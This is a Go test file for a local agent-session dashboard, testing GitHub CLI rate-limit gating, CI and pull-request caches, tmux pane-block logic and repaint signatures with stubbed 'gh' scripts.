func TestGHFailure(t *testing.T) {
	for _, tc := range []struct {
		stderr            string
		rateLimited, noPR bool
	}{
		{"no pull requests found for branch \"fix-1\"\n", false, true},
		{"GraphQL: API rate limit exceeded for user ID 1.\n", true, false},
		{"HTTP 403: You have exceeded a secondary rate limit.\n", true, false},
		{"HTTP 429: Too Many Requests\n", true, false},
		{"HTTP 403: Resource not accessible by integration\n", false, false},
	} {
		rl, noPR := ghFailure(&exec.ExitError{Stderr: []byte(tc.stderr)})
		if rl != tc.rateLimited || noPR != tc.noPR {
			t.Errorf("ghFailure(%q) = %t, %t; want %t, %t", tc.stderr, rl, noPR, tc.rateLimited, tc.noPR)
		}
	}
}

// While the gate is limited, get serves the last good value (stale or not)
// without a lookup, force or no force; a lookup that trips it keeps the old
// value; and the gate clears ghRateLimitBackoff after the trip.
func TestCwdCacheGate(t *testing.T) {
	now := time.Date(2026, 11, 11, 12, 0, 0, 0, time.UTC)
	gate := &ghGate{}
	calls, trip := 0, false
	c := &cwdCache[string]{m: map[string]cwdEntry[string]{}, gate: gate, lookup: func(string) string {
		calls++
		if trip {
			gate.trip(now.Add(cwdTTL))
			return ""
		}
		return "good"
	}}
	c.get("/wt", now)
	trip = true
	if got := c.get("/wt", now.Add(cwdTTL)); got != "good" || calls != 2 {
		t.Fatalf("tripping lookup: got %q after %d lookups, want good after 2", got, calls)
	}
	trip = false
	c.expire(now.Add(2 * cwdTTL))
	if got := c.get("/wt", now.Add(2*cwdTTL)); got != "good" || calls != 2 {
		t.Errorf("limited, forced: got %q after %d lookups, want good after 2", got, calls)
	}
	if got := c.get("/other", now.Add(2*cwdTTL)); got != "" || calls != 2 {
		t.Errorf("limited miss: got %q after %d lookups, want empty after 2", got, calls)
	}
	if !gate.limited(now.Add(cwdTTL+ghRateLimitBackoff-time.Second)) || gate.limited(now.Add(cwdTTL+ghRateLimitBackoff)) {
		t.Error("gate should hold for exactly ghRateLimitBackoff after the trip")
	}
	if c.get("/wt", now.Add(cwdTTL+ghRateLimitBackoff)); calls != 3 {
		t.Errorf("after the backoff: %d lookups, want 3", calls)
	}
}

// enrichCI never looks up a main/master row, still looks up a branch-less one
// (a timed-out gitBranch), and looks up two cwds under one worktree root once.
func TestEnrichCIKeys(t *testing.T) {
	now := time.Date(2026, 11, 11, 12, 0, 0, 0, time.UTC)
	var mu sync.Mutex
	looked := map[string]int{}
	ci := &cwdCache[ciResult]{m: map[string]cwdEntry[ciResult]{}, lookup: func(key string) ciResult {
		mu.Lock()
		looked[key]++
		mu.Unlock()
		return ciResult{State: "green", PRNumber: 7}
	}}
	roots := &cwdCache[string]{m: map[string]cwdEntry[string]{}, lookup: func(cwd string) string {
		if cwd == "/notgit/x" {
			return "" // unresolved: the key falls back to the cwd
		}
		return filepath.Dir(cwd)
	}}
	agents := []Agent{
		{Branch: "main", Cwd: "/repo/x"},
		{Branch: "master", Cwd: "/legacy/x"},
		{Branch: "", Cwd: "/timedout/x"},
		{Branch: "fix-1", Cwd: "/wt/a"},
		{Branch: "fix-1", Cwd: "/wt/b"},
		{Branch: "fix-2", Cwd: "/notgit/x"},
	}
	enrichCI(agents, roots, ci, now)
	if want := map[string]int{"/timedout": 1, "/wt": 1, "/notgit/x": 1}; !maps.Equal(looked, want) {
		t.Errorf("lookups = %v, want %v", looked, want)
	}
	if agents[0].PRNumber != 0 || agents[4].PRNumber != 7 {
		t.Errorf("main row PR %d (want 0), shared-root row PR %d (want 7)", agents[0].PRNumber, agents[4].PRNumber)
	}
}

// The rate-limited note repaints a polling client both when it appears and when it clears.
func TestViewSignatureTracksRateLimited(t *testing.T) {
	if viewSignature(dashboardData{}) == viewSignature(dashboardData{GHRateLimited: true}) {
		t.Error("signature unchanged when GHRateLimited flipped")
	}
}

// The heading's count and total, and under ?debug=1 each row's mem cell,
// repaint on a 256 MiB bucket change or unknown↔known, never on sub-bucket drift.
func TestViewSignatureTracksMemory(t *testing.T) {
	const mib = 1 << 10 // KiB per MiB
	sig := func(count int, total, row int64, debug bool) string {
		return viewSignature(dashboardData{AgentCount: count, AgentMemKB: total, Debug: debug, Agents: []Agent{{SessionID: "s", MemKB: row}}})
	}
	base := sig(1, 300*mib, 300*mib, true)
	for _, tc := range []struct {
		name    string
		got     string
		changed bool
	}{
		{"count", sig(2, 300*mib, 300*mib, true), true},
		{"total bucket", sig(1, 600*mib, 300*mib, true), true},
		{"total drift", sig(1, 310*mib, 300*mib, true), false},
		{"debug row bucket", sig(1, 300*mib, 600*mib, true), true},
		{"debug row drift", sig(1, 300*mib, 310*mib, true), false},
	} {
		if (tc.got != base) != tc.changed {
			t.Errorf("%s: signature changed = %t, want %t", tc.name, tc.got != base, tc.changed)
		}
	}
	if sig(1, 0, 0, true) == sig(1, 100*mib, 0, true) {
		t.Error("signature unchanged when the total went 0 → under a bucket")
	}
	if sig(1, 0, 0, true) == sig(1, 0, 100*mib, true) {
		t.Error("signature unchanged when a debug row's mem went 0 → under a bucket")
	}
	if sig(1, 0, 0, false) != sig(1, 0, 600*mib, false) {
		t.Error("signature tracks per-row mem outside the debug view, which does not render it")
	}
}

// Every gh-backed lookup trips the gate on a rate-limited stderr, and lookupCI
// alone marks a confirmed "no PR". The fake gh fails the call named by fail
// (its first two args) with stderr; any other call gets an open PR with an id.
func TestGHLookupsTripGate(t *testing.T) {
	const limit = "GraphQL: API rate limit exceeded for user ID 1."
	ci := func(g *ghGate) bool { return lookupCI(t.TempDir(), g).NoPR }
	for _, tc := range []struct {
		name, fail, stderr string
		run                func(*ghGate) bool // reports NoPR
		limited, noPR      bool
	}{
		{"pr view rate limited", "pr view", limit, ci, true, false},
		{"no PR", "pr view", `no pull requests found for branch "x"`, ci, false, true},
		{"merge queue rate limited", "api graphql", limit, ci, true, false},
		{"ledger final rate limited", "pr view", limit, func(g *ghGate) bool { return lookupPRFinal("o/r#1", g).NoPR }, true, false},
		{"open PRs rate limited", "pr list", limit, func(g *ghGate) bool { lookupOpenPRs("o/r", g); return false }, true, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			script := fmt.Sprintf("#!/bin/sh\nif [ \"$1 $2\" = %q ]; then echo %q >&2; exit 1; fi\n"+
				"echo '{\"id\":\"PR_1\",\"number\":1,\"state\":\"OPEN\",\"statusCheckRollup\":[]}'\n", tc.fail, tc.stderr)
			if err := os.WriteFile(filepath.Join(dir, "gh"), []byte(script), 0o755); err != nil {
				t.Fatal(err)
			}
			t.Setenv("PATH", dir)
			g := &ghGate{}
			noPR := tc.run(g)
			if got := g.limited(time.Now()); got != tc.limited || noPR != tc.noPR {
				t.Errorf("limited = %t, NoPR = %t; want %t, %t", got, noPR, tc.limited, tc.noPR)
			}
		})
	}
}

// A merged PR's queue history reaches lookupCI's ViaQueue, while the ledger's
// final-state lookup skips that graphql call (only a live row is adopted).
func TestMergedPRQueueLookup(t *testing.T) {
	dir := t.TempDir()
	ran := filepath.Join(dir, "graphql-ran")
	script := "#!/bin/sh\nif [ \"$1 $2\" = 'api graphql' ]; then echo >" + ran + "\n" +
		`echo '{"data":{"node":{"mergeQueueEntry":null,"timelineItems":{"nodes":[{"__typename":"AddedToMergeQueueEvent"},{"__typename":"RemovedFromMergeQueueEvent","reason":"MERGED"}]}}}}'` +
		"\nexit 0; fi\n" + `echo '{"id":"PR_1","number":1,"state":"MERGED","mergedAt":"2026-10-18T11:45:00Z","statusCheckRollup":[]}'` + "\n"
	if err := os.WriteFile(filepath.Join(dir, "gh"), []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", dir)
	if r := lookupPRFinal("o/r#1", &ghGate{}); r.Done != "merged" || r.ViaQueue {
		t.Errorf("lookupPRFinal = %+v, want merged without ViaQueue", r)
	}
	if _, err := os.Stat(ran); err == nil {
		t.Error("lookupPRFinal ran the merge-queue graphql call for a merged PR")
	}
	if r := lookupCI(t.TempDir(), &ghGate{}); r.Done != "merged" || !r.ViaQueue {
		t.Errorf("lookupCI = %+v, want merged via the queue", r)
	}
}

// The ledger's finals and the open-PR cache serve their old value, and run no
// gh, once the gate they were built with trips.
func TestGHCachesHonourGate(t *testing.T) {
	dir := t.TempDir()
	ran := filepath.Join(dir, "ran")
	if err := os.WriteFile(filepath.Join(dir, "gh"), []byte("#!/bin/sh\necho >"+ran+"\nexit 1\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", dir)
	now := time.Now()
	g := &ghGate{}
	finals, open := newQueueLedger(g).finals, newOpenPRCache(g)
	finals.m["o/r#1"] = cwdEntry[ciResult]{val: ciResult{Done: "merged"}, at: now.Add(-time.Hour)}
	open.m["o/r"] = cwdEntry[[]openPR]{val: []openPR{{Number: 1}}, at: now.Add(-time.Hour)}
	g.trip(now)
	if got := finals.get("o/r#1", now); got.Done != "merged" {
		t.Errorf("finals = %+v, want the old merged value", got)
	}
	if got := open.get("o/r", now); len(got) != 1 {
		t.Errorf("open PRs = %+v, want the old list", got)
	}
	if _, err := os.Stat(ran); err == nil {
		t.Error("gh ran while the gate was limited")
	}
}

// A get waiting on an in-flight lookup that trips the gate gets the old value, not the blank.
func TestCwdCacheGateInflightWaiter(t *testing.T) {
	now := time.Date(2026, 11, 11, 12, 0, 0, 0, time.UTC)
	gate := &ghGate{}
	var calls atomic.Int32
	started, release := make(chan struct{}), make(chan struct{})
	c := &cwdCache[string]{m: map[string]cwdEntry[string]{"/wt": {val: "good", at: now.Add(-time.Hour)}}, gate: gate, lookup: func(string) string {
		calls.Add(1)
		close(started)
		<-release
		gate.trip(now)
		return ""
	}}
	got := make(chan string, 2)
	go func() { got <- c.get("/wt", now) }()
	<-started
	go func() { got <- c.get("/wt", now) }()
	// A waiter leaves no observable trace, so a late one passes without covering the waiter path.
	time.Sleep(50 * time.Millisecond)
	close(release)
	for range 2 {
		if v := <-got; v != "good" {
			t.Errorf("got %q, want the old value", v)
		}
	}
	if calls.Load() != 1 {
		t.Errorf("%d lookups, want 1", calls.Load())
	}
}

// A tripped gate sets GHRateLimited and puts the note in the rendered meta line.
func TestDashboardRateLimitedNote(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	db := openTestDB(t)
	gate := &ghGate{}
	gate.trip(time.Now())
	data, err := buildDashboardData(httptest.NewRequest(http.MethodGet, "/", nil), db, newCICache(nil), &peekConfig{cache: newPaneCache()}, &actionConfig{ghGate: gate})
	if err != nil {
		t.Fatal(err)
	}
	if !data.GHRateLimited {
		t.Fatal("GHRateLimited not set")
	}
	var buf bytes.Buffer
	if err := dashboardTmpl.Execute(&buf, data); err != nil {
		t.Fatal(err)
	}
	_, meta, _ := strings.Cut(buf.String(), `<div class="ck-meta">`)
	meta, _, _ = strings.Cut(meta, "</div>")
	if !strings.Contains(meta, "GitHub rate limited") {
		t.Errorf("meta line %q lacks the rate-limit note", meta)
	}
}

// newServeConfigs hands every gh-backed cache the one gate the meta line reads,
// so a rate limit seen by any of them holds them all back.
func TestNewServeConfigsSharesOneGate(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	peek, act := newServeConfigs("127.0.0.1", false, paneLinesDefault, false)
	if act.roots != peek.roots || act.repos != peek.repos {
		t.Error("act and peek must share one roots and one repos cache, or teardown's ciKey misses enrichCI's entries")
	}
	g := act.ghGate
	if g == nil || act.ci.gate != g || act.ledger.finals.gate != g || act.openPRs.gate != g {
		t.Errorf("gates: act %p, ci %p, finals %p, open PRs %p; want one shared non-nil gate", g, act.ci.gate, act.ledger.finals.gate, act.openPRs.gate)
	}
}

// gh runs git in the DB-sourced cwd; the stub stands in for that git call.
// The graphql call needs no repo, so it must not run there either.
func TestLookupCIIgnoresPlantedFSMonitor(t *testing.T) {
	dir, marker := plantedRepo(t)
	tmp := t.TempDir()
	ran, apiDir := filepath.Join(tmp, "ran"), filepath.Join(tmp, "api-dir")
	stub := writeStub(t, "gh", `case $1 in
pr) git status >/dev/null && touch `+ran+` && echo '{"id":"PR_1","state":"OPEN"}' ;;
api) pwd >`+apiDir+`; exit 1 ;;
esac`)
	t.Setenv("PATH", filepath.Dir(stub)+string(os.PathListSeparator)+os.Getenv("PATH"))
	lookupCI(dir, &ghGate{})
	if _, err := os.Stat(ran); err != nil {
		t.Fatal("stub gh or its git status did not run")
	}
	assertNoMarker(t, marker)
	got, err := os.ReadFile(apiDir)
	if err != nil {
		t.Fatal("gh api graphql did not run")
	}
	wd, err := os.Getwd()
	if err != nil {
		t.Fatal(err)
	}
	wantDir, err := filepath.EvalSymlinks(wd)
	if err != nil {
		t.Fatal(err)
	}
	gotDir, err := filepath.EvalSymlinks(strings.TrimSpace(string(got)))
	if err != nil {
		t.Fatalf("resolve graphql cwd %q: %v", got, err)
	}
	if gotDir != wantDir {
		t.Errorf("gh api graphql ran in %q, want the process cwd %q", gotDir, wantDir)
	}
}

// primedPanes is a paneCache already holding panes and their foreground
// groups at now, so a test runs neither tmux nor ps.
func primedPanes(panes map[string]livePane, fg map[string]int, now time.Time) *paneCache {
	return &paneCache{set: panes, at: now, fg: paneFG{m: fg, at: now}}
}

// A pane block holds while its pane is listed with the stored pid and busy, or
// cannot be checked; it lapses for good once the pane is idle, gone from a
// non-empty listing or holds another process, until a re-block.
func TestApplyPaneBlocks(t *testing.T) {
	now := time.Date(2026, 11, 22, 10, 0, 0, 0, time.UTC)
	panes := map[string]livePane{
		"%1": {pid: 10, sessionID: "$1", windowID: "@1", window: "1", command: "claude"},
		"%2": {pid: 20, sessionID: "$1", windowID: "@1", window: "1", command: "npm"},
		"%3": {pid: 30, sessionID: "$1", windowID: "@2", window: "build", command: "python"},
		"%4": {pid: 40, sessionID: "$1", windowID: "@2", window: "build", command: "bash"},
		"%5": {pid: 50, sessionID: "$1", windowID: "@2", window: "build", command: "bash"},
		"%6": {pid: 60, sessionID: "$1", windowID: "@2", window: "build", command: "bash"},
	}
	fg := map[string]int{"%2": 21, "%3": 31, "%4": 40, "%5": 51}
	blocks := []PaneBlock{
		{"same", "%2", 20, "t"}, {"other", "%3", 30, "t"}, {"idle", "%4", 40, "t"}, {"reused", "%5", 55, "t"},
		{"unread", "%6", 60, "t"}, {"gone", "%9", 90, "t"}, {"both", "%2", 20, "t"},
	}
	fresh := func() []Agent {
		return []Agent{
			{SessionID: "same", TmuxPane: "%1", Status: statusWaiting},
			{SessionID: "other", TmuxPane: "%1", Status: statusNeedsYou, StatusRank: 1},
			{SessionID: "idle", TmuxPane: "%1", Status: statusWaiting},
			{SessionID: "reused", TmuxPane: "%1", Status: statusWaiting},
			{SessionID: "unread", TmuxPane: "%1", Status: statusWaiting},
			{SessionID: "gone", TmuxPane: "%1", Status: statusWaiting},
			{SessionID: "both", TmuxPane: "%1", Status: statusBlocked, StatusRank: rankBackground, BlockedOn: "fix-1", BlockedOnSession: "x"},
		}
	}
	byID := func(agents []Agent) map[string]Agent {
		m := map[string]Agent{}
		for _, a := range agents {
			m[a.SessionID] = a
		}
		return m
	}
	cache := primedPanes(panes, fg, now)
	agents := fresh()
	applyPaneBlocks(agents, blocks, cache, true, now)
	got := byID(agents)
	for id, label := range map[string]string{"same": "same window · npm", "other": "window build · python", "unread": "window build · bash"} {
		if a := got[id]; a.Status != statusBlocked || a.StatusRank != rankBackground || a.BlockedOn != label || a.BlockedOnPane != blocks[slices.IndexFunc(blocks, func(b PaneBlock) bool { return b.Blocked == id })].Pane {
			t.Errorf("%s = %+v, want blocked on %q", id, a, label)
		}
	}
	for _, id := range []string{"idle", "reused", "gone"} {
		if a := got[id]; a.Status != statusWaiting || a.BlockedOn != "" || a.BlockedOnPane != "" {
			t.Errorf("%s = %+v, want the block lapsed", id, a)
		}
	}
	if a := got["both"]; a.BlockedOn != "fix-1" || a.BlockedOnPane != "" || !slices.Equal(a.BlockedAlso, []string{"same window · npm"}) {
		t.Errorf("both = %+v, want the session block's chip, the pane hidden behind it", a)
	}

	// A lapse is permanent: %4 busy again does not revive its block, but a re-block (new ts) holds.
	fg["%4"] = 41
	agents = fresh()
	applyPaneBlocks(agents, append(slices.Clone(blocks), PaneBlock{"reblocked", "%4", 40, "t2"}), cache, true, now)
	if a := byID(agents)["idle"]; a.BlockedOn != "" {
		t.Errorf("idle after %%4 went busy = %+v, want the lapse kept", a)
	}
	agents = append(fresh(), Agent{SessionID: "reblocked", TmuxPane: "%1", Status: statusWaiting})
	applyPaneBlocks(agents, []PaneBlock{{"reblocked", "%4", 40, "t2"}}, cache, true, now)
	if a := byID(agents)["reblocked"]; a.BlockedOn != "window build · bash" {
		t.Errorf("reblocked = %+v, want blocked", a)
	}

	// An empty listing (tmux unreachable) is no evidence: a block holds, on a bare label.
	agents = []Agent{{SessionID: "x", TmuxPane: "%1", Status: statusWaiting}}
	applyPaneBlocks(agents, []PaneBlock{{"x", "%2", 20, "t"}}, primedPanes(map[string]livePane{}, nil, now), true, now)
	if a := agents[0]; a.Status != statusBlocked || a.BlockedOn != "pane %2" || a.BlockedOnPane != "%2" {
		t.Errorf("tmux down: %+v, want blocked on a bare pane label", a)
	}

	// A read-only peer's chip names only the pane, never its window or command.
	agents = []Agent{{SessionID: "same", TmuxPane: "%1", Status: statusWaiting}}
	applyPaneBlocks(agents, blocks[:1], cache, false, now)
	if a := agents[0]; a.Status != statusBlocked || a.BlockedOn != "pane %2" {
		t.Errorf("read-only peer: %+v, want blocked on \"pane %%2\"", a)
	}
}

// The pane memo may predate a block (and its job), so a reading, listing or
// ps, taken before the block's ts cannot lapse it; one taken at or after can.
func TestApplyPaneBlocksIgnoresReadingBeforeBlock(t *testing.T) {
	now := time.Date(2026, 11, 22, 10, 0, 0, 0, time.UTC)
	before, after := now.Add(-2*time.Second), now.Add(time.Second)
	panes := map[string]livePane{"%1": {pid: 10, sessionID: "$1"}, "%2": {pid: 20, sessionID: "$1"}}
	idle := map[string]int{"%1": 11, "%2": 20}
	b := PaneBlock{"a", "%2", 20, now.Format(time.RFC3339Nano)}
	for name, c := range map[string]struct {
		cache     *paneCache
		at        time.Time
		wantLapse bool
	}{
		"stale ps says idle":           {&paneCache{set: panes, at: now, fg: paneFG{m: idle, at: before}}, now, false},
		"stale listing lacks the pane": {&paneCache{set: map[string]livePane{"%1": panes["%1"]}, at: before, fg: paneFG{m: idle, at: now}}, now, false},
		"stale listing shows another pid": {&paneCache{set: map[string]livePane{"%1": panes["%1"], "%2": {pid: 99, sessionID: "$1"}}, at: before,
			fg: paneFG{m: map[string]int{"%1": 11, "%2": 21}, at: now}}, now, false},
		"fresh ps says idle": {primedPanes(panes, idle, after), after, true},
	} {
		agents := []Agent{{SessionID: "a", TmuxPane: "%1", Status: statusWaiting}}
		applyPaneBlocks(agents, []PaneBlock{b}, c.cache, true, c.at)
		if held := agents[0].Status == statusBlocked; held == c.wantLapse || c.cache.lapsed[b] != c.wantLapse {
			t.Errorf("%s: %+v, lapsed = %v; want lapse %v", name, agents[0], c.cache.lapsed[b], c.wantLapse)
		}
	}
}

// With no pane block on a shown row, applyPaneBlocks runs neither tmux nor ps.
func TestApplyPaneBlocksLazy(t *testing.T) {
	now := time.Date(2026, 11, 22, 10, 0, 0, 0, time.UTC)
	t.Setenv("PATH", t.TempDir()) // no tmux: a listing would be empty, not an error
	calls := 0
	old := readTpgids
	readTpgids = func([]int) map[int]int { calls++; return nil }
	t.Cleanup(func() { readTpgids = old })
	cache := newPaneCache()
	applyPaneBlocks([]Agent{{SessionID: "a"}}, []PaneBlock{{"off-roster", "%2", 20, "t"}}, cache, true, now)
	if cache.set != nil || calls != 0 {
		t.Errorf("listed = %v, ps calls = %d; want neither", cache.set != nil, calls)
	}
}

// The picker offers each row the busy panes of its own tmux session that no
// row (shown or not) runs in, same window first, then by label.
func TestSetBlockPanes(t *testing.T) {
	now := time.Date(2026, 11, 22, 10, 0, 0, 0, time.UTC)
	panes := map[string]livePane{
		"%1": {pid: 10, sessionID: "$1", windowID: "@1", window: "1", command: "claude"},
		"%2": {pid: 20, sessionID: "$1", windowID: "@1", window: "1", command: "npm"},
		"%3": {pid: 30, sessionID: "$1", windowID: "@1", window: "1", command: "make"},
		"%4": {pid: 40, sessionID: "$1", windowID: "@2", window: "b", command: "bash"},
		"%5": {pid: 50, sessionID: "$1", windowID: "@3", window: "b", command: "make"},
		"%6": {pid: 60, sessionID: "$1", windowID: "@4", window: "a", command: "cargo"},
		"%7": {pid: 70, sessionID: "$2", windowID: "@5", window: "1", command: "claude"},
		"%8": {pid: 80, sessionID: "$2", windowID: "@6", window: "2", command: "npm"},
	}
	fg := map[string]int{"%1": 11, "%2": 21, "%3": 31, "%4": 40, "%5": 51, "%6": 61, "%7": 71, "%8": 81}
	roster := []Agent{{SessionID: "a", TmuxPane: "%1"}, {SessionID: "b", TmuxPane: "%7"}, {SessionID: "c", TmuxPane: "%99"}}
	all := append(slices.Clone(roster), Agent{SessionID: "filtered", TmuxPane: "%3"})
	setBlockPanes(roster, all, primedPanes(panes, fg, now), now)
	ids := func(a Agent) (out []string) {
		for _, p := range a.BlockPanes {
			out = append(out, p.ID+" "+p.Label)
		}
		return out
	}
	if got, want := ids(roster[0]), []string{"%2 same window · npm", "%6 window a · cargo", "%5 window b · make"}; !slices.Equal(got, want) {
		t.Errorf("a = %q, want %q", got, want)
	}
	if got, want := ids(roster[1]), []string{"%8 window 2 · npm"}; !slices.Equal(got, want) {
		t.Errorf("b = %q, want %q", got, want)
	}
	if roster[2].BlockPanes != nil {
		t.Errorf("unlisted row = %v, want none", roster[2].BlockPanes)
	}
}

// Only an exec peer's render builds the picker's pane options, so a non-exec
// peer's board runs no ps for them.
func TestBuildDashboardDataBlockPanesOnlyForExecPeer(t *testing.T) {
	stubPanes(t)
	calls := 0
	stubbed := readTpgids
	readTpgids = func(pids []int) map[int]int { calls++; return stubbed(pids) }
	t.Cleanup(func() { readTpgids = stubbed })
	db := openTestDB(t)
	seedPaneRows(t, db, time.Now().UTC())
	cfg := &actionConfig{enabled: true, token: "tok"}
	for _, c := range []struct {
		addr      string
		wantCalls int
		want      []blockPane
	}{
		{"192.168.1.5:5555", 0, nil},
		{"127.0.0.1:5555", 1, []blockPane{{ID: "%2", Label: "same window · npm", sameWindow: true}}},
	} {
		r := httptest.NewRequest(http.MethodGet, "/", nil)
		r.RemoteAddr, r.Host = c.addr, "127.0.0.1:4555"
		d, err := buildDashboardData(r, db, newCICache(nil), &peekConfig{cache: newPaneCache()}, cfg)
		if err != nil {
			t.Fatal(err)
		}
		i := slices.IndexFunc(d.Agents, func(a Agent) bool { return a.SessionID == "a" })
		if i < 0 || !slices.Equal(d.Agents[i].BlockPanes, c.want) || calls != c.wantCalls {
			t.Errorf("%s: agents = %+v after %d ps calls, want a offered %v after %d", c.addr, d.Agents, calls, c.want, c.wantCalls)
		}
	}
}

// The render's exec gate decides the pane chip's label: a non-exec peer sees
// only the pane id, an exec peer its window and command.
func TestBuildDashboardDataPaneChipLabelByPeer(t *testing.T) {
	stubPanes(t)
	db := openTestDB(t)
	now := time.Now().UTC()
	seedPaneRows(t, db, now)
	if err := addPaneBlock(db, "a", "%2", 20, now.Add(-time.Minute)); err != nil {
		t.Fatal(err)
	}
	cfg := &actionConfig{enabled: true, token: "tok"}
	for addr, want := range map[string]string{"192.168.1.5:5555": "pane %2", "127.0.0.1:5555": "same window · npm"} {
		r := httptest.NewRequest(http.MethodGet, "/", nil)
		r.RemoteAddr, r.Host = addr, "127.0.0.1:4555"
		d, err := buildDashboardData(r, db, newCICache(nil), &peekConfig{cache: newPaneCache()}, cfg)
		if err != nil {
			t.Fatal(err)
		}
		i := slices.IndexFunc(d.Agents, func(a Agent) bool { return a.SessionID == "a" })
		if i < 0 || d.Agents[i].BlockedOn != want {
			t.Errorf("%s: agents = %+v, want a blocked on %q", addr, d.Agents, want)
		}
	}
}

// The pane chip and the picker's pane options are hashed, so a block landing
// or lapsing, or a pane starting or finishing a job, repaints the board.
func TestViewSignature_TracksBlockPanes(t *testing.T) {
	base := dashboardData{Agents: []Agent{{SessionID: "s1", Status: statusBlocked, BlockedOn: "same window · npm", BlockedOnPane: "%2",
		BlockPanes: []blockPane{{ID: "%3", Label: "window 2 · make"}}}}}
	vary := func(f func(*Agent)) dashboardData {
		d := base
		d.Agents = slices.Clone(base.Agents)
		d.Agents[0].BlockPanes = slices.Clone(base.Agents[0].BlockPanes)
		f(&d.Agents[0])
		return d
	}
	for name, d := range map[string]dashboardData{
		"chip pane":     vary(func(a *Agent) { a.BlockedOnPane = "%4" }),
		"hidden block":  vary(func(a *Agent) { a.BlockedAlso = []string{"PR #7"} }),
		"picker pane":   vary(func(a *Agent) { a.BlockPanes[0].ID = "%5" }),
		"picker label":  vary(func(a *Agent) { a.BlockPanes[0].Label = "window 2 · cargo" }),
		"picker opened": vary(func(a *Agent) { a.BlockPanes = append(a.BlockPanes, blockPane{ID: "%6", Label: "window 3 · npm"}) }),
	} {
		if viewSignature(base) == viewSignature(d) {
			t.Errorf("%s: signature unchanged", name)
		}
	}
	// An unexported ordering hint is not part of the signature.
	if viewSignature(base) != viewSignature(vary(func(a *Agent) { a.BlockPanes[0].sameWindow = true })) {
		t.Error("sameWindow: signature changed")
	}
}
